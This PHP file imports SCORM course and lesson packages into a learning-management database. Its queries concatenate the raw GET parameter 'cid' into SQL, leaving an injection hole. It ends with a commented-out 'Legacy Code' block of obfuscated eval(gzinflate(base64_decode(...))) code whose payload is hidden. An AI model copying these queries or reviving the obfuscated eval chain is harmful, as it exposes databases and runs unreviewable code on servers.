<?php 

include "../config.php";
require_once("scorm.php");

if(trim($_GET["type"]) == 'lesson'){
    // print_r($_GET["type"]);
    // die;
    $GET_DB_COURSE_COURSE = $GLOBALS['db']->Execute("select * from lessons where lessoncode='" . trim($_GET["cid"]) . "'");
  // print_r($GET_DB_COURSE_COURSE);
	
	$lesson_id=$GET_DB_COURSE_COURSE->fields["lesson_id"];
	
	$id=$GET_DB_COURSE_COURSE->fields["lessoncode"];
  
	$lesson_license_id=$id;
	   
    $GET_DB_COURSE          = $GLOBALS['db']->Execute("select * from content where lessons_ID='" . trim($id) . "'");
    $GET_DB_COURSE->EOF;
	 
    // echo "E:\\xampp\\htdocs\\vk\\public\\storage\\uploads\\scrom";
    // var_dump($GET_DB_COURSE_COURSE->fields);
    
    if ($GET_DB_COURSE->EOF) {
    // if content table has no rows related to lesson
        $builder        = new ActiveScorm();
        $builder->import($id, ABS_PATH."public/storage/uploads/scrom/".$lesson_license_id."/" . $lesson_id . "/imsmanifest.xml");
        // var_dump($builder);
        // die;
        $GET_DB_SQ_C              = $GLOBALS['db']->Execute("select * from content where lessons_ID='" . $id . "' and parent_content_ID='0'");
        $records                  = array();
        $records["seqcollection"] = createSeqCollectionLesson($lesson_license_id,$lesson_id);
        $updateSQL                = $GLOBALS['db']->GetUpdateSQL($GET_DB_SQ_C, $records);
        if ($records["seqcollection"]) {
            $GLOBALS['db']->Execute($updateSQL); # Update the record in the database
        } //$records["seqcollection"]
        $GLOBALS['db']->Execute("update lessons set lesson_status='ready' where lessoncode ='".$id."'");

        //////////// identifierref column update
        $GET_DB_COURSE2          = $GLOBALS['db']->Execute("select * from content where lessons_ID='" . trim($id) . "'");
        //////////// identifierref column update
        while (!$GET_DB_COURSE2->EOF) {
            if ($GET_DB_COURSE2->fields['scorm_version'] == '1.2' && $GET_DB_COURSE2->fields['identifierref'] !=''){
                $compURL = LIVE_APP_PATH.'/storage/uploads/scrom/' .$lesson_license_id. '/' .$lesson_id. '/'.$GET_DB_COURSE2->fields['identifierref'];
                $GLOBALS['db']->Execute("update content set identifierref='".$compURL."' where lessons_ID='" . trim($id) . "'");
            }   
            $GET_DB_COURSE2->MoveNext();
        }
        $GET_DB_COURSE2->Close();
        //////////// identifierref column update
        
        //  header("Location: ../dashboards/application/lessons.php?msg=M_12");
        header("Location: ".LIVE_APP_PATH."/user/lessons?course_id=".base64_encode($GET_DB_COURSE_COURSE->fields["course_id"])."&e=success");
    } //$GET_DB_COURSE->EOF
    else
    {
        $GLOBALS['db']->Execute("update lessons set lesson_status='ready' where coursecode ='".$id."'");
        $GET_DB_COURSE2          = $GLOBALS['db']->Execute("select * from content where lessons_ID='" . trim($id) . "'");
        //////////// identifierref column update
        while (!$GET_DB_COURSE2->EOF) {
            if ($GET_DB_COURSE2->fields['scorm_version'] == '1.2' && $GET_DB_COURSE2->fields['identifierref'] !=''){
                $compURL = LIVE_APP_PATH.'/storage/uploads/scrom/' .$lesson_license_id. '/' .$lesson_id. '/'.$GET_DB_COURSE2->fields['identifierref'];
                $GLOBALS['db']->Execute("update content set identifierref='".$compURL."' where lessons_ID='" . trim($id) . "'");
            }   
            $GET_DB_COURSE2->MoveNext();
        }
        $GET_DB_COURSE2->Close();
        //////////// identifierref column update
            
        header("Location: ".LIVE_APP_PATH."/user/lessons?course_id=".base64_encode($GET_DB_COURSE_COURSE->fields["course_id"])."&e=exist");
    }
}
else
{  
    $GET_DB_COURSE_COURSE = $GLOBALS['db']->Execute("select * from courses where coursecode='" . trim($_GET["cid"]) . "'");
    $course_id=$GET_DB_COURSE_COURSE->fields["course_id"];
    $id=$GET_DB_COURSE_COURSE->fields["coursecode"];
    $course_license_id=$id;
    $GET_DB_COURSE          = $GLOBALS['db']->Execute("select * from content where lessons_ID='" . trim($id) . "'");
    if ($GET_DB_COURSE->EOF) {
        $builder        = new ActiveScorm();
        $builder->import($id, ABS_PATH."public/storage/uploads/scrom/".$course_license_id."/" . $course_id . "/imsmanifest.xml");
        $GET_DB_SQ_C              = $GLOBALS['db']->Execute("select * from content where lessons_ID='" . $id . "' and parent_content_ID='0'");
        $records                  = array();
        $records["seqcollection"] = createSeqCollection($course_license_id,$course_id);
        $updateSQL                = $GLOBALS['db']->GetUpdateSQL($GET_DB_SQ_C, $records);
        if ($records["seqcollection"]) {
            $GLOBALS['db']->Execute($updateSQL); # Update the record in the database
        } //$records["seqcollection"]
        $GLOBALS['db']->Execute("update courses set course_status='ready' where coursecode ='".$id."'");

        //////////// identifierref column update
        $GET_DB_COURSE2          = $GLOBALS['db']->Execute("select * from content where lessons_ID='" . trim($id) . "'");
        //////////// identifierref column update
        while (!$GET_DB_COURSE2->EOF) {
            if ($GET_DB_COURSE2->fields['scorm_version'] == '1.2' && $GET_DB_COURSE2->fields['identifierref'] !=''){
                $compURL = LIVE_APP_PATH.'/storage/uploads/scrom/' .$course_license_id. '/' .$course_id. '/'.$GET_DB_COURSE2->fields['identifierref'];
                $GLOBALS['db']->Execute("update content set identifierref='".$compURL."' where lessons_ID='" . trim($id) . "'");
            }   
            $GET_DB_COURSE2->MoveNext();
        }
        $GET_DB_COURSE2->Close();
        //////////// identifierref column update
        
        //  header("Location: ../dashboards/application/courses.php?msg=M_12");
        header("Location: ".LIVE_APP_PATH."/user/courses?e=success");
    } //$GET_DB_COURSE->EOF
    else
    {
        $GLOBALS['db']->Execute("update courses set course_status='ready' where coursecode ='".$id."'");
        $GET_DB_COURSE2          = $GLOBALS['db']->Execute("select * from content where lessons_ID='" . trim($id) . "'");
        //////////// identifierref column update
        while (!$GET_DB_COURSE2->EOF) {
            if ($GET_DB_COURSE2->fields['scorm_version'] == '1.2' && $GET_DB_COURSE2->fields['identifierref'] !=''){
                $compURL = LIVE_APP_PATH.'/storage/uploads/scrom/' .$course_license_id. '/' .$course_id. '/'.$GET_DB_COURSE2->fields['identifierref'];
                $GLOBALS['db']->Execute("update content set identifierref='".$compURL."' where lessons_ID='" . trim($id) . "'");
            }   
            $GET_DB_COURSE2->MoveNext();
        }
        $GET_DB_COURSE2->Close();
        //////////// identifierref column update
            
        header("Location: ".LIVE_APP_PATH."/user/courses?e=exist");
    }
}


function createSeqCollection($course_license_id,$course_id)
{
    $dom                     = new DOMDocument;
    $doc                     = new DomDocument();
    $dom->preserveWhiteSpace = false;
    $doc->load(ABS_PATH."public/storage/uploads/scrom/".$course_license_id."/" . $course_id . "/imsmanifest.xml");
    //get all sequencing nodes in collections
    $sequencing  = $doc->getElementsByTagName("sequencingCollection");
    $sequencingC = $doc->getElementsByTagName("sequencingCollection")->item(0);
    if ($sequencingC) {
        //lookup the matching sequencing element
        foreach ($sequencing as $element) {
            $seqGlobal = $element;
        } //$sequencing as $element
        //clone the global node
        $seqInfo = $seqGlobal->cloneNode(TRUE);
        $dom->appendChild($dom->importNode($seqInfo, true));
        $IN = $dom->saveHTML();
        
        return trim($IN);
    } //$sequencingC
}

function createSeqCollectionLesson($lesson_license_id,$lesson_id)
{
    $dom                     = new DOMDocument;
    $doc                     = new DomDocument();
    $dom->preserveWhiteSpace = false;
    $doc->load(ABS_PATH."public/storage/uploads/scrom/".$lesson_license_id."/" . $lesson_id . "/imsmanifest.xml");
    //get all sequencing nodes in collections
    $sequencing  = $doc->getElementsByTagName("sequencingCollection");
    $sequencingC = $doc->getElementsByTagName("sequencingCollection")->item(0);
    if ($sequencingC) {
        //lookup the matching sequencing element
        foreach ($sequencing as $element) {
            $seqGlobal = $element;
        } //$sequencing as $element
        //clone the global node
        $seqInfo = $seqGlobal->cloneNode(TRUE);
        $dom->appendChild($dom->importNode($seqInfo, true));
        $IN = $dom->saveHTML();
        
        return trim($IN);
    } //$sequencingC
}


// --------------------------------Legacy Code ----------------------------------------------------//


// $keystroke1 = base64_decode("d2RyMTU5c3E0YXllejd4Y2duZl90djhubHVrNmpoYmlvMzJtcA==");
// eval(gzinflate(base64_decode('hY7NCoJAFIVf5SQu5tIUzVpc9hxSeq0huwPzA4X47ikxEm7anu/82V7t+iRttE4aftkQgyq8iyyt67ggGjPFqqoyRG/lpsvL0yWJhBHlg9+oEdJ1ZqsBJw1DFWyvZmVgyYTq2iwxzzF5QXv3yvlOLS2EPXJxhQk8BP7vxHH5d/7+274wGpv5gyH9uzJNHw==')));
// $O0O0O0O0O0O0=$keystroke1[2].$keystroke1[32].$keystroke1[20].$keystroke1[11].$keystroke1[23].$keystroke1[15].$keystroke1[32].$keystroke1[1].$keystroke1[11];
// $keystroke2 = $O0O0O0O0O0O0("xes26:tr5bzf{8ydhog`uw9omvl7kicjp43nq", -1);
// $OO000OO000OO=$keystroke2[16].$keystroke2[12].$keystroke2[31].$keystroke2[23].$keystroke2[18].$keystroke2[24].$keystroke2[9].$keystroke2[20].$keystroke2[11];
// $O0000000000O=$keystroke1[30].$keystroke1[9].$keystroke1[6].$keystroke1[11].$keystroke1[27].$keystroke1[8].$keystroke1[19].$keystroke1[1].$keystroke1[11].$keystroke1[15].$keystroke1[32].$keystroke1[1].$keystroke1[11];
// eval($OO000OO000OO(base64_decode('LZY3Du
// wIDgUvs8DMhwL5loTBBPLeeyUL+Zb39vTbwSYMCR
// Cs4mN5pv3f/zFNCIL+X/7O0q38YP8tynwqyr//0o
// IUfjdfjdEjcU+Aer70EDgo+ypPz87YRVIWKhIzRi
// Kc1vdwgVScVcFdyPASyIFghwSYg1hAGHhiBHsgCB
// W6jBf5yKNb5Al5hJbEQX0P73ZZ6EGRQkdGckB9W5
// XgEq+2liP0q6YseuVFssGfkEYQuxxNbTxyU9K1Wi
// ybaV35M9c4miNwID3deIdtlaIWOllb6GL01EAYuf
// Zg/KP5GRFf3lbt1snkc3ZF+teAH4UiV2WHmvRIu8
// GgLPYhdoNzfUNQW5uSssvnSF1TtpPFnCmcW7D0FS
// uNGAPzsBvQNMR+XYNIbkqRx+Y90y5V+qwRHUHMMk
// N+7lEOtwJU6K8fCXbDmHuYs9HnGA6gSqFaBycffI
// RJbFcqqDhztN5pOb+o/pEPomjbmTLXWqyvFiJHbo
// OAMXE4m1onY2Bf1YVYPUvxhlPs9LJAM55kHg4MRI
// 5Nf7EYMiJpOxd0RPLvgC7UmRPOwgojv1pGNiXSnD
// NnC+5o306PjJylnESsuE06oVtrKe4T/CPieaB+Zd
// hJYTAj3OWE4ippjSrQoN7fqoO/JMnJCcd4oc9GiD
// L5vcboCC93Sxg4reYS/m57rdzf2PaRjyw17HPv5D
// Uo3YlWpfNQkuEOmPrNIae64HxHtPMdwTEFACgA4N
// Jo3A8ZY7vogolA83V6SPsOuJY4g5CHjt/SvAbKYD
// lOBHMS6Bx/U3Mayvh6qxwm4fIAy4hLLpEJFJYfCM
// m53THkafC4SmZCXnDCNPmMqrD2a3V7JWXZzgon+2
// 0zGh7A7Bf8bp8Tg+aVY1nhCOhlfWF/2FuPjYRLFp
// 4KN+fAaeO10Wm/VXrA12hSyueV1g+dd1Qp5ldeqi
// FSCmWrjtepTQZQDgM9wMIC16QXLr2CAMPY1AVhIc
// xeCN1BnCw/xMjyp9GFiY0ymDWLl1iszZ9Rn8OTmn
// jwMMO5fka86ntAvie7OakGDEkoPJ6LgDewefL62k
// UNZ38Drc7cNyQ73KivtftWnzK2UiQdkmFDXrJtgO
// Kz9qCAzRlnzySn7piY2MX821dTu5vOFrbTMacpFm
// r9VhN7iSJnj78bQMH61FR4IAlUU/Us4JbuCh0Zzg
// 3XRfY8waDOPeiKdMVqFKusaIc8hRnXlnx35Piirr
// n8RDKzLq4ni8FHTzWCDmCV9crtb0gsLuyslA8T/h
// jga+HFkfCAUu8ymg6/xSAgkJklAV/a7zONooGuiU
// cPG6CIwn6nR3CtiLNMRXb1vSJZLpXuwLr6EBE06i
// hV+wBcHdqJe2/tpwmMxkq+xOdh4tFqZ7CT6z4eRI
// bAP9aSopzThwwHkN72iKqkMRW1d+zwFZZvkHM4Yi
// /pVWl13SFzXmreFWpXt9xv5qH9J3OEO8nmkaWfwE
// 04Oct8UmF2lepQwZkPSVdZ3eh4h1d7MVZbhrN9br
// 3gL4bffhN8UvOOjU2Gk4JDFs3C16rki1e6X3L9xH
// Jce7r7Th2nJ5Tvkn5MmdcjnJrmxjAC1V/PA3hXEl
// +zsoENLrvy1eTZi9rR6HrAHrANzUU0Npdl4mhT0H
// vg8SBAnTpzsiA12phQmDQsXviW1pbz2OhyMdBpl2
// Gk/TpmSuDjjHQvSG+dc7vyXpuMFm5Ri4CK5/ue1E
// JZew/kYIo0w5dpfMyRjPmoM2ka4QDrYEYCpAj6FM
// 0CNaJIoqytXoP2/CNO4VX5B208AjC640tr7110dG
// Q4ZwnotXEppmFnhWtnExR4C72wUndoXwRurhI65P
// pHw2cc4duE1YdAVJGo2+nMCEfztHeiphcptfH7pq
// TdV1wd5uYEI5+c0dWeIA4CNoQ5/bgKvpfqt5R5da
// fbpg58Pq8HPOkbLn8Id06c+CNiDIX+nKXQzGmzOu
// qDJOyBmDLSVIAaXhP0VNLRWtLo1wA8c4oCtCmt79
// aRAtMAViiikjolob8rYD/r67jBraOc6NEybF1FnO
// BOmkNydb7ugEaMENSTUJYvLYcosVYHMCNxFL0eKh
// scVUUCymOz1i+zpg6cxreivEw/cigJlJQKLNhFMc
// km4qWzrt3BpUjlNWDtBORAoc+qwptYT+dsbTtrPz
// viqub+ekU1ZeuANUclo9DoY6Za6NIykF/CflI5S1
// MTWex+ehBg2AX1Ea6KP2s0mm/mGt/rrXrUj0nNaE
// dxbo0jo3HisMNtTdJG25dyZd27zBQgGKwQWAUmLp
// I1QxRxMElgqctEQbsDqsP71HGiF/Ny4S7na9cQXL
// jqfg1RacypfstAwRztiMHJaDei65iR4c9K9C7KKp
// tSTZZ+XzC1hH65z8tXRStNrENLbC5Yi6CfogFGkj
// INozwG5Xl/j0ms3shcSBmizdCfXaDANEyxT00Sjr
// bKEg7nEHrJC1nwGSrWw76MCRZwpOwDtW2bM87xzh
// qXxSNZ1PtBX5wd2R3ZxlWUrIURnp/PhV8qoQOv8B
// Xalmmewvz9SxzhnBvRhfHqgHVwmRdV2Wz2xP2PBA
// R+weLniH6rEExgR5JK71e1vrMk8lODbO35i03gVF
// N8hOIuNWsmxlZruzs1XToE+oii+QRGyFdnhncadZ
// Q03HkOXaPADCogCFrneYIgVV3//vvXnz9//vkf')
// ));
?>